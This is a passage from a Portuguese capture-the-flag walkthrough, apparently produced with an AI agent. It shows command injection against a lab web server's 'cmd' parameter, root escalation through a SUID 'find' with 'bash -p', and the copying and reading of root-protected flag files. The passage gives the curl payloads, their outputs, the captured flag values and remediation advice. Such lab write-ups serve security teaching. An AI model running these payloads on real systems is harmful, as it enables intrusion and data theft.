### Etapa 5b — Verificar euid=0 com find SUID

Antes de usar o find para ler flags, confirmamos que ele realmente executa com euid=0.

**Payload executado no alvo — não executar isoladamente no atacante.**

🖥️ **Na interface (Firefox ou terminal):**
```
http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/+-name+'*.txt'+-maxdepth+1+-exec+/bin/bash+-p+-c+'id'+\;
```

🤖 **Como eu fiz (headless):**
```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/+-name+'*.txt'+-maxdepth+1+-exec+/bin/bash+-p+-c+'id'+\;"
```

**Fluxo do que acontece:**
```
HTTP → workinginprogress.php recebe cmd=/usr/bin/find ...
PHP executa: /usr/bin/find / -name '*.txt' -maxdepth 1 -exec /bin/bash -p -c 'id' \;
find (roda com euid=root por causa do SUID) encontra arquivos .txt
Para cada arquivo encontrado, executa: /bin/bash -p -c 'id'
bash -p preserva o euid do processo pai (root)
id imprime os identificadores do processo atual
```

**Saída obtida (trecho):**
```
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
```

**`euid=0(root)`** — escalada de privilégios confirmada!

| Campo | Significado |
|---|---|
| `uid=33(www-data)` | Usuário real que iniciou o processo: www-data |
| `gid=33(www-data)` | Grupo real: www-data |
| `euid=0(root)` | Usuário efetivo durante a execução: **root** (por causa do SUID) |
| `egid=0(root)` | Grupo efetivo durante a execução: **root** |

O `euid` (effective user ID) é o que o SO usa para checar permissões de leitura/escrita/execução. Com `euid=0`, temos permissão para acessar **qualquer arquivo** do sistema.

---

## 8. Fase 6 — Captura das Flags

### Etapa 6a — Listar o diretório /root

Antes de ler uma flag, precisamos descobrir onde ela está. Usando o `find` com SUID para listar o `/root/`:

**Payload executado no alvo — não executar isoladamente no atacante.**

🖥️ **Na interface (Firefox):**
```
http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/root+-maxdepth+2+2>/dev/null
```

🤖 **Como eu fiz:**
```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/root+-maxdepth+2+2>/dev/null"
```

**Tabela de parâmetros:**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `/root` | Diretório inicial do scan | O home do root — onde ficam as flags |
| `-maxdepth 2` | Limita a busca a 2 níveis de profundidade | Evita scan recursivo desnecessário |
| `2>/dev/null` | Descarta erros | Sem SUID já teríamos "Permission denied" — aqui é só segurança |

**Saída obtida:**
```
/root
/root/.local
/root/.local/share
/root/.bashrc
/root/proof.txt
/root/root.txt
/root/.bash_history
/root/.profile
```

**O que observar:** dois arquivos `.txt` candidatos a flag:
- `/root/proof.txt` — padrão OffSec para a flag de root
- `/root/root.txt` — nome alternativo; pode ser isca

**Regra da lição P9 do CLAUDE.md:** leia o **conteúdo** de todos os candidatos — `root.txt` pode conter "Your flag is in another file..." (isca clássica).

---

### Etapa 6b — Listar o diretório /home

**Payload executado no alvo — não executar isoladamente no atacante.**

🤖 **Como eu fiz:**
```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/home+-maxdepth+4+2>/dev/null"
```

**Saída obtida:**
```
/home
/home/local.txt
/home/cuong
/home/cuong/.bash_logout
/home/cuong/.bashrc
/home/cuong/.bash_history
/home/cuong/.profile
```

**O que observar:** `/home/local.txt` na raiz de `/home/` (não dentro de uma pasta de usuário) — é o padrão OffSec para a flag de usuário.

---

### Etapa 6c — Ler as flags com find SUID

**Estratégia:** usamos o `find` com SUID + `-exec cp` para copiar os arquivos protegidos para o webroot (`/var/www/html/`), onde `www-data` tem permissão de leitura. Depois lemos via HTTP.

**Por que `cp` em vez de `cat`?**
Em shells não-interativas (como a injeção via HTTP), capturar a saída de `-exec cat {}` é difícil por causa de escapes e codificação de URL. Copiar para o webroot e ler com `curl` é mais confiável.

**Payload executado no alvo — não executar isoladamente no atacante.**

**Copiando a flag de usuário:**

```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/home/local.txt+-exec+cp+/home/local.txt+/var/www/html/local.txt+\;"
```

**Lendo a flag de usuário:**
```bash
curl -s http://192.168.200.20/local.txt
```

**Saída obtida:**
```
acf07d641e014a4cf7cf751dbe0f9adc
```

**Copiando e lendo o proof.txt (root):**
```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/root/proof.txt+-exec+cp+/root/proof.txt+/var/www/html/proof.txt+\;"
```
```bash
curl -s http://192.168.200.20/proof.txt
```

**Saída obtida:**
```
4c7b6b57c382c5a1ba3ab4ba38f4551c
```

**Verificando o root.txt (suspeito de ser isca):**
```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=/usr/bin/find+/root/root.txt+-exec+cp+/root/root.txt+/var/www/html/root_check.txt+\;"
```
```bash
curl -s http://192.168.200.20/root_check.txt
```

**Saída obtida:**
```
Your flag is in another file...
```

Confirmado: `root.txt` era isca. A flag real estava em `proof.txt`.

---

### Resumo das Flags

| Flag | Arquivo | Valor |
|---|---|---|
| User | `/home/local.txt` | `acf07d641e014a4cf7cf751dbe0f9adc` |
| Root | `/root/proof.txt` | `4c7b6b57c382c5a1ba3ab4ba38f4551c` |

---

## 9. Causa Raiz e Correção

| Vulnerabilidade | Localização | Causa Raiz | Correção |
|---|---|---|---|
| **Segredo exposto em HTML** | Comentário `<!-- base64 -->` em `index.html` | Desenvolvedor deixou path de endpoint oculto codificado em base64 no código-fonte (base64 NÃO é criptografia) | Remover todo comentário com informação sensível do HTML; nunca confiar em obscuridade |
| **Command Injection** | `workinginprogress.php?cmd=` | Entrada do usuário passada diretamente para `shell_exec()` sem nenhuma validação ou sanitização | Nunca passar entrada do usuário para funções de execução de shell; usar funções nativas (ex: `ping()` equivalente em PHP); validar estritamente com allowlist de caracteres permitidos |
| **SUID no /usr/bin/find** | `/usr/bin/find` | Permissão SUID atribuída manualmente a um binário de uso geral — permite execução arbitrária de comandos como root | Remover o SUID: `chmod u-s /usr/bin/find`. Auditar regularmente binários SUID: `find / -perm -4000 -type f` |
| **TODO list exposta publicamente** | `workinginprogress.php` | Arquivo de desenvolvimento acessível em produção revelou vulnerabilidades não corrigidas | Nunca publicar arquivos de dev/staging; usar `.htaccess` ou configuração de servidor para bloquear acesso |

---

## 10. Checklist do Pentester

Itens que **sempre** devem ser verificados em máquinas como esta:

- [ ] Ler o código-fonte de TODA página HTML (Ctrl+U no Firefox) antes de ferramentas de force brute
- [ ] Procurar padrões base64 em comentários HTML, cookies, cabeçalhos e respostas JSON
- [ ] Decodificar base64 em múltiplos níveis (pode ser encodado 2, 3 ou mais vezes)
- [ ] Verificar `robots.txt` — mas não confiar cegamente (pode ser troll)
- [ ] Ler o conteúdo de TODOS os arquivos `.txt` candidatos a flag antes de reportar (evita isca)
- [ ] `sudo -l` IMEDIATAMENTE após obter qualquer shell (mesmo que sudo não esteja instalado — confirmar rápido)
- [ ] `find / -perm -4000 -type f 2>/dev/null` para SUID antes de qualquer ferramenta automatizada
- [ ] Consultar GTFOBins para CADA binário com SUID não-padrão: `https://gtfobins.github.io/`
- [ ] Quando não há shell interativa, exfiltrar resultados via webroot ou listener HTTP

---

## 11. Glossário

| Termo | Definição |
|---|---|
| **SUID (Set User ID)** | Bit de permissão em executáveis Linux que faz o programa rodar com os privilégios do **dono do arquivo** (não de quem executa). Representado pelo `s` em `ls -la`: `-rwsr-xr-x` |
| **euid (Effective User ID)** | ID do usuário que o SO usa para checar permissões durante a execução de um processo. Se SUID está ativo, `euid` é o dono do arquivo, não quem iniciou o processo |
| **Command Injection** | Vulnerabilidade onde entrada do usuário é passada para o shell do sistema sem sanitização, permitindo execução de comandos arbitrários |
| **Reverse Shell** | Conexão de terminal que sai do alvo (vítima) em direção ao atacante; contorna firewalls de entrada |
| **Base64** | Esquema de **codificação** (não criptografia) que converte dados em texto usando 64 caracteres seguros; qualquer pessoa pode decodificar sem chave |
| **GTFOBins** | Base de dados pública (`https://gtfobins.github.io`) que documenta como binários Unix legítimos podem ser abusados para escalar privilégios, escapar de shells restritas, etc. |
| **webroot** | Diretório raiz do servidor web (ex: `/var/www/html/`); arquivos aqui são servidos publicamente via HTTP |
| **www-data** | Usuário padrão do servidor web Apache no Debian/Ubuntu; tem permissões limitadas ao webroot |
| **NSE (Nmap Scripting Engine)** | Motor de scripts do nmap (`-sC`); executa scripts automáticos que extraem informações extras dos serviços (títulos HTTP, banners, vulnerabilidades conhecidas) |
| **RCE (Remote Code Execution)** | Execução remota de código — capacidade de executar comandos arbitrários em um sistema remoto; é o objetivo de command injection |
| **Misconfiguration** | Configuração incorreta/insegura de um sistema; neste caso, SUID em `/usr/bin/find` é uma misconfiguration |
| **Privesc (Privilege Escalation)** | Escalada de privilégios — processo de ganhar mais permissões do que as inicialmente atribuídas (ex: de www-data para root) |
| **webshell** | Script (PHP, ASP, etc.) plantado no servidor que permite execução de comandos via HTTP |
| **PTY (Pseudo Terminal)** | Terminal virtual que simula um terminal físico; shells não-interativas (como reverse shells básicas) não têm PTY, o que limita alguns comandos |
| **CVE** | Common Vulnerabilities and Exposures — sistema de nomenclatura padronizado para vulnerabilidades de segurança conhecidas (ex: CVE-2021-44228) |
| **`/dev/null`** | Pseudo-dispositivo Linux que descarta tudo que for escrito nele; usar `2>/dev/null` descarta mensagens de erro |
| **`/dev/tcp`** | Pseudo-dispositivo Linux que o bash usa para abrir conexões TCP sem precisar de ferramentas externas (`/dev/tcp/IP/PORTA`) |
| **`2>&1`** | Redirecionamento de stderr (file descriptor 2) para o mesmo destino que stdout (file descriptor 1); `>` redireciona; `&1` referencia o fd 1 |
| **Sanitização** | Processo de limpar/validar entrada do usuário antes de usá-la em operações sensíveis (ex: escapar caracteres especiais antes de passar para o shell) |

---

## 12. Auditoria do Writeup

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter YAML | ✅ | tags, alvo, servico, cve, nivel, status, data presentes |
| A | A2 Índice navegável | ✅ | Índice com links após o cabeçalho |
| A | A3 Pré-requisitos antes da Fase 1 | ✅ | Tabela de IPs, ferramentas e portas |
| A | A4 "Como pensar" / cadeia de exploração | ✅ | Diagrama ASCII da cadeia completa |
| A | A5 Glossário | ✅ | Seção 11 com todos os termos |
| A | A6 Checklist final | ✅ | Seção 10 |
| A | A7 Causa raiz + correção | ✅ | Seção 9, tabela por vulnerabilidade |
| B | B1 Frases-gatilho sem suporte | ✅ | Todas as decisões têm hipótese + evidência antes |
| B | B2 Variáveis de shell no corpo | ✅ | IPs reais (192.168.200.20, 192.168.45.240) em todos os comandos; nota de substituição em pré-requisitos |
| B | B3 Saídas truncadas sem aviso | ✅ | Todas as saídas são reais e completas |
| B | B4 Comandos sem tabela de parâmetros | ✅ | Tabelas em nmap, curl, nc, find |
| B | B5 Caminhos sem descoberta anterior | ✅ | `/root/proof.txt` precedido por `find /root`; `/home/local.txt` precedido por `find /home` |
| B | B6 Scripts externos sem conteúdo | ✅ | Nenhum script externo usado nesta exploração |
| B | B7 Comandos destrutivos sem aviso ⚠️ | ✅ | Comandos `cp` para webroot têm aviso de payload remoto |
| B | B8 Fontes externas sem URL | ✅ | GTFOBins com URL completa em Fase 5 |
| B | B9 Operadores não explicados | ✅ | `|`, `2>&1`, `2>/dev/null`, `&&`, `$()`, `-d` explicados nas tabelas e no texto |
| B | B10 Payloads remotos sem distinção | ✅ | Todos os comandos executados no alvo têm rótulo "Payload executado no alvo" |
| B | B11 Callbacks sem dado bruto | ✅ | Saída real de cada `curl` mostrada completa |
| B | B12 Artefatos sem ciclo de vida | ✅ | Nenhum artefato criado nesta máquina além dos arquivos copiados para webroot |
| B | B13 Técnica pretendida vs. real | ✅ | Método de exfiltração via cp + curl explicado e justificado |
| B | B14 IPs sem origem verificável | ✅ | IP do atacante tem instrução de descoberta via `ip addr show tun0` |
| C | C1/C2 Glossário completo | ✅ | SUID, euid, RCE, PTY, Command Injection, etc. todos presentes |
| D | D1 Ordem linear | ✅ | Nenhuma seção referencia resultado de seção futura |
| D | D2 Flags precedidas por ls/find | ✅ | find /root e find /home mostrados antes de ler as flags |
| D | D3 Ordem de transporte remoto | ✅ | cp (criar) → curl (ler) em ordem correta |
| E | E1 Ferramenta com "Objetivo:" | ✅ | nmap, curl, whatweb, find, nc com objetivo declarado |
| E | E2 Pré-requisitos vs. corpo | ✅ | Todas as ferramentas dos pré-requisitos aparecem no corpo |
| F | F1 Teste do leitor frio | ✅ | Cada fase indica a máquina de execução e o processo interpretador |
| F | F2 Reprodução sequencial | ✅ | Listener iniciado antes do payload; IPs descobertos antes de usados |
| F | F3 Pensamento ofensivo narrado | ✅ | Hipóteses formuladas antes de cada teste (parâmetros, base64, SUID) |
| F | F4 Comandos explicados ao nível de interpretação | ✅ | Tabelas de parâmetros e explicação de cada operador |
